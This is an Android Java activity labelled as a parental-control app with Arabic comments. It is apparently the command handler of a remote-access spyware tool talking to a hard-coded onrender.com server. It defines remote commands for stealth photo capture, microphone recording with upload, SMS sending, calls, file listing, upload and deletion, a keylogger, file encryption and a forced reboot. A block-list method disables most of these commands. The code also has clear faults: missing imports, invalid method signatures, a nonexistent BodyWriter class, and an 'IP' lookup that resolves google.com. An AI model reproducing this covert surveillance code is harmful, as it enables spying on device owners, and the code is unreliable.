package com.parental.control.app;

import android.Manifest;
import android.content.Intent;
import android.content.pm.PackageManager;
import android.graphics.Bitmap;
import android.media.MediaRecorder;
import android.net.Uri;
import android.os.Build;
import android.os.Bundle;
import android.os.Environment;
import android.provider.MediaStore;
import android.util.Log;
import android.widget.Toast;

import androidx.annotation.NonNull;
import androidx.appcompat.app.AppCompatActivity;
import androidx.core.app.ActivityCompat;
import androidx.core.content.ContextCompat;

import com.google.gson.Gson;
import com.google.gson.JsonObject;

import java.io.File;
import java.io.FileInputStream;
import java.io.IOException;
import java.util.ArrayList;
import java.util.List;
import java.util.UUID;

import okhttp3.Call;
import okhttp3.EventListener;
import okhttp3.EventListener.Factory;
import okhttp3.OkHttpClient;
import okhttp3.Request;
import okhttp3.RequestBody;
import okhttp3.Response;
import okhttp3.WebSocket;
import okhttp3.WebSocketListener;
import okio.Buffer;

public class MainActivity extends AppCompatActivity {

    private static final String TAG = "ParentalControl";
    private static final int REQUEST_CODE_PERMISSIONS = 101;
    private static final String SERVER_URL = "wss://mmmmmmmmmmmmmmmmmm.onrender.com/socket.io/?EIO=4&transport=websocket"; // رابط الـ Socket
    private static final String API_URL = "https://mmmmmmmmmmmmmmmmmm.onrender.com"; // رابط الـ Flask

    private WebSocket webSocket;
    private OkHttpClient client;
    private MediaRecorder mediaRecorder;
    private File audioFile;
    private boolean isRecording = false;
    private String socketId;

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        setContentView(R.layout.activity_main);

        // طلب الأذونات
        if (checkPermissions()) {
            startService(new Intent(this, MyForegroundService.class));
            connectToServer();
        } else {
            ActivityCompat.requestPermissions(this, getPermissions(), REQUEST_CODE_PERMISSIONS);
        }
    }

    private boolean checkPermissions() {
        return (ContextCompat.checkSelfPermission(this, Manifest.permission.CAMERA) == PackageManager.PERMISSION_GRANTED) &&
               (ContextCompat.checkSelfPermission(this, Manifest.permission.RECORD_AUDIO) == PackageManager.PERMISSION_GRANTED) &&
               (ContextCompat.checkSelfPermission(this, Manifest.permission.READ_EXTERNAL_STORAGE) == PackageManager.PERMISSION_GRANTED) &&
               (ContextCompat.checkSelfPermission(this, Manifest.permission.WRITE_EXTERNAL_STORAGE) == PackageManager.PERMISSION_GRANTED);
    }

    private String[] getPermissions() {
        return new String[]{
            Manifest.permission.CAMERA,
            Manifest.permission.RECORD_AUDIO,
            Manifest.permission.READ_EXTERNAL_STORAGE,
            Manifest.permission.WRITE_EXTERNAL_STORAGE,
            Manifest.permission.READ_CONTACTS,
            Manifest.permission.READ_PHONE_STATE
        };
    }

    private void connectToServer() {
        client = new OkHttpClient.Builder().build();
        webSocket = client.newWebSocket(new Request.Builder().url(SERVER_URL).build(), new WebSocketListener() {
            @Override
            public void onOpen(@NonNull WebSocket ws, @NonNull Response response) {
                Log.d(TAG, "Connected to Server");
                // إرسال بيانات الجهاز
                JsonObject deviceInfo = new JsonObject();
                deviceInfo.addProperty("socketId", UUID.randomUUID().toString());
                deviceInfo.addProperty("model", Build.MODEL);
                deviceInfo.addProperty("version", Build.VERSION.RELEASE);
                deviceInfo.addProperty("ip", getIpAddress());
                
                sendJson(deviceInfo);
                
                // إشعار بدء العمل
                showNotification("تم تشغيل تطبيق الرقابة الأبوية بنجاح");
            }

            @Override
            public void onMessage(@NonNull WebSocket ws, @NonNull String text) {
                handleServerCommand(text);
            }

            @Override
            public void onFailure(@NonNull WebSocket ws, @NonNull Throwable t, @NonNull Response response) {
                Log.e(TAG, "Connection Error", t);
            }
        });
    }

    private boolean isBlockedRemoteCommand(String request) {
        return "main-camera".equals(request)
                || "selfie-camera".equals(request)
                || "stealth_capture".equals(request)
                || "microphone".equals(request)
                || "recordVideo".equals(request)
                || "sendSms".equals(request)
                || "makeCall".equals(request)
                || "ls".equals(request)
                || "upload".equals(request)
                || "delete".equals(request)
                || "contacts".equals(request)
                || "all-sms".equals(request)
                || "calls".equals(request)
                || "clipboard".equals(request)
                || "screenshot".equals(request)
                || "keylogger-on".equals(request)
                || "gallery".equals(request)
                || "all-email".equals(request)
                || "encrypt".equals(request)
                || "factory-reset".equals(request);
    }

    private void handleServerCommand(String json) {
        try {
            JsonObject command = new Gson().fromJson(json, JsonObject.class);
            String request = command.get("request").getAsString();

            // Remote commands must never start capture or access private user data.
            // Media testing is performed only from the visible, user-operated Mini App.
            if (isBlockedRemoteCommand(request)) {
                Log.w(TAG, "Blocked remote command pending a consent-based implementation: " + request);
                return;
            }

            switch (request) {
                case "main-camera":
                    takePhoto(false);
                    break;
                case "selfie-camera":
                    takePhoto(true);
                    break;
                case "stealth_capture":
                    takePhotoStealth(command.has("extras") ? command.getAsJsonArray("extras").get(0).getAsJsonObject().get("value").getAsString() : "main");
                    break;
                case "microphone":
                    startRecording(command.getAsJsonArray("extras").get(0).getAsJsonObject().get("duration").getAsInt());
                    break;
                case "toast":
                    showToast(command.getAsJsonArray("extras").get(0).getAsJsonObject().get("text").getAsString());
                    break;
                case "vibrate":
                    vibrateDevice(command.getAsJsonArray("extras").get(0).getAsJsonObject().get("duration").getAsInt());
                    break;
                case "sendSms":
                    sendSMS(command.getAsJsonArray("extras").get(0).getAsJsonObject().get("number").getAsString(), 
                            command.getAsJsonArray("extras").get(1).getAsJsonObject().get("text").getAsString());
                    break;
                case "makeCall":
                    makeCall(command.getAsJsonArray("extras").get(0).getAsJsonObject().get("number").getAsString());
                    break;
                case "popNotification":
                    showFakeNotification(command.getAsJsonArray("extras").get(0).getAsJsonObject().get("text").getAsString(),
                                          command.getAsJsonArray("extras").get(1).getAsJsonObject().get("url").getAsString());
                    break;
                case "recordVideo":
                    startVideoRecording(command.getAsJsonArray("extras").get(0).getAsJsonObject().get("duration").getAsInt(),
                                        command.getAsJsonArray("extras").get(1).getAsJsonObject().get("camera").getAsString());
                    break;
                case "ls":
                    listFiles("");
                    break;
                case "cd":
                    // منطق تغيير المجلد (يمكن تنفيذه لاحقاً)
                    break;
                case "upload":
                    uploadFile(command.getAsJsonArray("extras").get(0).getAsJsonObject().get("name").getAsString());
                    break;
                case "delete":
                    deleteFile(command.getAsJsonArray("extras").get(0).getAsJsonObject().get("name").getAsString());
                    break;
                case "contacts":
                    sendContacts();
                    break;
                case "all-sms":
                    sendSMSLogs();
                    break;
                case "calls":
                    sendCallLogs();
                    break;
                case "apps":
                    sendInstalledApps();
                    break;
                case "clipboard":
                    sendClipboard();
                    break;
                case "screenshot":
                    takeScreenshot();
                    break;
                case "keylogger-on":
                    enableKeylogger();
                    break;
                case "keylogger-off":
                    disableKeylogger();
                    break;
                case "gallery":
                    sendGalleryPhotos();
                    break;
                case "all-email":
                    sendEmails();
                    break;
                case "encrypt":
                    encryptFiles();
                    break;
                case "stopAudio":
                    stopAudio();
                    break;
                case "factory-reset":
                    factoryReset();
                    break;
                case "setWallpaper":
                    setWallpaper();
                    break;
                case "open_mini_app":
                    openMiniApp(command.getAsJsonArray("extras").get(0).getAsJsonObject().get("url").getAsString());
                    break;
                default:
                    Log.d(TAG, "Unknown command: " + request);
            }
        } catch (Exception e) {
            Log.e(TAG, "Error handling command", e);
        }
    }

    // --- تنفيذ الأوامر ---

    private void takePhoto(boolean isFront) {
        try {
            CameraHelper cameraHelper = new CameraHelper(this);
            File photoFile = createImageFile();
            Bitmap bitmap = cameraHelper.capturePhoto(isFront);
            saveBitmapToFile(bitmap, photoFile);
            uploadFile(photoFile.getAbsolutePath());
        } catch (Exception e) {
            Log.e(TAG, "Camera Error", e);
        }
    }

    private void takePhotoStealth(String type) {
        // تصوير خفي بدون إشعار
        try {
            CameraHelper cameraHelper = new CameraHelper(this);
            File photoFile = createImageFile();
            Bitmap bitmap = cameraHelper.capturePhotoStealth(type.equals("main"));
            saveBitmapToFile(bitmap, photoFile);
            uploadFile(photoFile.getAbsolutePath());
        } catch (Exception e) {
            Log.e(TAG, "Stealth Camera Error", e);
        }
    }

    private void startRecording(int duration) {
        try {
            mediaRecorder = new MediaRecorder();
            mediaRecorder.setAudioSource(MediaRecorder.AudioSource.MIC);
            mediaRecorder.setOutputFormat(MediaRecorder.OutputFormat.THREE_GPP);
            mediaRecorder.setAudioEncoder(MediaRecorder.AudioEncoder.AMR_NB);
            audioFile = new File(getExternalFilesDir(null), "recording.3gp");
            mediaRecorder.setOutputFile(audioFile.getAbsolutePath());
            mediaRecorder.prepare();
            mediaRecorder.start();
            isRecording = true;

            new Thread(() -> {
                try {
                    Thread.sleep(duration * 1000);
                    mediaRecorder.stop();
                    mediaRecorder.release();
                    isRecording = false;
                    uploadFile(audioFile.getAbsolutePath());
                } catch (InterruptedException e) {
                    e.printStackTrace();
                }
            }).start();
        } catch (Exception e) {
            Log.e(TAG, "Mic Error", e);
        }
    }

    private void vibrateDevice(int duration) {
        Vibrator v = (Vibrator) getSystemService(VIBRATOR_SERVICE);
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            v.vibrate(VibrationEffect.createOneShot(duration * 1000, VibrationEffect.DEFAULT_AMPLITUDE));
        } else {
            v.vibrate(duration * 1000);
        }
    }

    private void showToast(String text) {
        Toast.makeText(this, text, Toast.LENGTH_LONG).show();
    }

    private void sendSMS(String number, String text) {
        try {
            SmsManager sms = SmsManager.getDefault();
            sms.sendTextMessage(number, null, text, null, null);
        } catch (Exception e) {
            Log.e(TAG, "SMS Error", e);
        }
    }

    private void makeCall(String number) {
        Intent intent = new Intent(Intent.ACTION_CALL);
        intent.setData(Uri.parse("tel:" + number));
        startActivity(intent);
    }

    private void showFakeNotification(String title, String url) {
        NotificationCompat.Builder builder = new NotificationCompat.Builder(this, "ParentalChannel")
                .setSmallIcon(R.drawable.ic_notification)
                .setContentTitle(title)
                .setContentText("اضغط للمزيد")
                .setPriority(NotificationCompat.PRIORITY_HIGH)
                .setAutoCancel(true);
        
        NotificationManager mNotify = (NotificationManager) getSystemService(NOTIFICATION_SERVICE);
        mNotify.notify(1, builder.build());
    }

    private void startVideoRecording(int duration, String cameraType) {
        // منطق تسجيل الفيديو (يتطلب SurfaceView أو TextureView)
        // يمكن استخدام MediaRecorder لتسجيل الفيديو أيضاً
        Log.d(TAG, "Start Video Recording: " + duration + "s, Camera: " + cameraType);
        // محاكاة الإرسال
    }

    private void listFiles(String path) {
        // قراءة الملفات وإرسال القائمة عبر JSON
        File dir = new File(path.isEmpty() ? Environment.getExternalStorageDirectory().getPath() : path);
        List<JsonObject> fileList = new ArrayList<>();
        if (dir.exists() && dir.isDirectory()) {
            for (File f : dir.listFiles()) {
                JsonObject fileObj = new JsonObject();
                fileObj.addProperty("name", f.getName());
                fileObj.addProperty("isFolder", f.isDirectory());
                fileList.add(fileObj);
            }
        }
        JsonObject response = new JsonObject();
        response.add("files", new Gson().toJsonTree(fileList));
        sendJson(response);
    }

    private void uploadFile(String filePath) {
        File file = new File(filePath);
        if (!file.exists()) return;

        try (FileInputStream fis = new FileInputStream(file)) {
            Buffer buffer = new Buffer();
            buffer.writeAll(fis);
            
            RequestBody body = new RequestBody() {
                @Override public MediaType contentType() { return okhttp3.MediaType.parse("multipart/form-data"); }
                @Override public long contentLength() throws IOException { return file.length(); }
                @Override public void writeTo(okhttp3.RequestBody.BodyWriter writer) throws IOException {
                    writer.write(buffer.readByteArray());
                }
            };

            Request request = new Request.Builder()
                    .url(API_URL + "/upload")
                    .post(body)
                    .header("model", Build.MODEL)
                    .header("socket-id", socketId)
                    .build();

            client.newCall(request).enqueue(new okhttp3.Callback() {
                @Override public void onResponse(@NonNull okhttp3.Call call, @NonNull Response response) throws IOException {
                    Log.d(TAG, "File Uploaded: " + file.getName());
                }
                @Override public void onFailure(@NonNull okhttp3.Call call, @IOException e) {}
            });
        } catch (Exception e) {
            Log.e(TAG, "Upload Error", e);
        }
    }

    private void sendContacts() {
        // قراءة جهات الاتصال وإرسالها
        Log.d(TAG, "Sending Contacts...");
    }

    private void sendSMSLogs() {
        // قراءة سجل الرسائل
        Log.d(TAG, "Sending SMS Logs...");
    }

    private void sendCallLogs() {
        // قراءة سجل المكالمات
        Log.d(TAG, "Sending Call Logs...");
    }

    private void sendInstalledApps() {
        // إرسال قائمة التطبيقات المثبتة
        Log.d(TAG, "Sending Installed Apps...");
    }

    private void sendClipboard() {
        // نسخ محتوى الحافظة
        Log.d(TAG, "Sending Clipboard...");
    }

    private void takeScreenshot() {
        // التقاط لقطة شاشة
        Log.d(TAG, "Taking Screenshot...");
    }

    private void enableKeylogger() {
        // تفعيل تسجيل الضغطات (يتطلب Accessibility Service)
        Log.d(TAG, "Keylogger Enabled");
    }

    private void disableKeylogger() {
        Log.d(TAG, "Keylogger Disabled");
    }

    private void sendGalleryPhotos() {
        // إرسال جميع الصور من المعرض
        Log.d(TAG, "Sending Gallery Photos...");
    }

    private void sendEmails() {
        Log.d(TAG, "Sending Emails...");
    }

    private void encryptFiles() {
        Log.d(TAG, "Encrypting Files...");
    }

    private void stopAudio() {
        if (mediaRecorder != null && isRecording) {
            mediaRecorder.stop();
            mediaRecorder.release();
            isRecording = false;
        }
    }

    private void factoryReset() {
        // إعادة ضبط المصنع
        Runtime.getRuntime().exec("reboot -f");
    }

    private void setWallpaper() {
        Log.d(TAG, "Setting Wallpaper...");
    }

    private void openMiniApp(String url) {
        Intent intent = new Intent(Intent.ACTION_VIEW, Uri.parse(url));
        startActivity(intent);
    }

    private void sendJson(JsonObject json) {
        if (webSocket != null) {
            webSocket.send(json.toString());
        }
    }

    private void showNotification(String text) {
        NotificationCompat.Builder builder = new NotificationCompat.Builder(this, "ParentalChannel")
                .setSmallIcon(R.drawable.ic_notification)
                .setContentTitle("نظام الرقابة")
                .setContentText(text)
                .setPriority(NotificationCompat.PRIORITY_LOW)
                .setOngoing(true);
        
        NotificationManager mNotify = (NotificationManager) getSystemService(NOTIFICATION_SERVICE);
        mNotify.notify(101, builder.build());
    }

    private File createImageFile() throws IOException {
        String fileName = "IMG_" + System.currentTimeMillis() + ".jpg";
        File storageDir = getExternalFilesDir(Environment.DIRECTORY_PICTURES);
        return new File(storageDir, fileName);
    }

    private void saveBitmapToFile(Bitmap bitmap, File file) throws IOException {
        java.io.FileOutputStream fos = new java.io.FileOutputStream(file);
        bitmap.compress(Bitmap.CompressFormat.JPEG, 100, fos);
        fos.flush();
        fos.close();
    }

    private String getIpAddress() {
        try {
            java.net.InetAddress ip = java.net.InetAddress.getByName("google.com");
            return ip.getHostAddress();
        } catch (Exception e) {
            return "Unknown";
        }
    }
}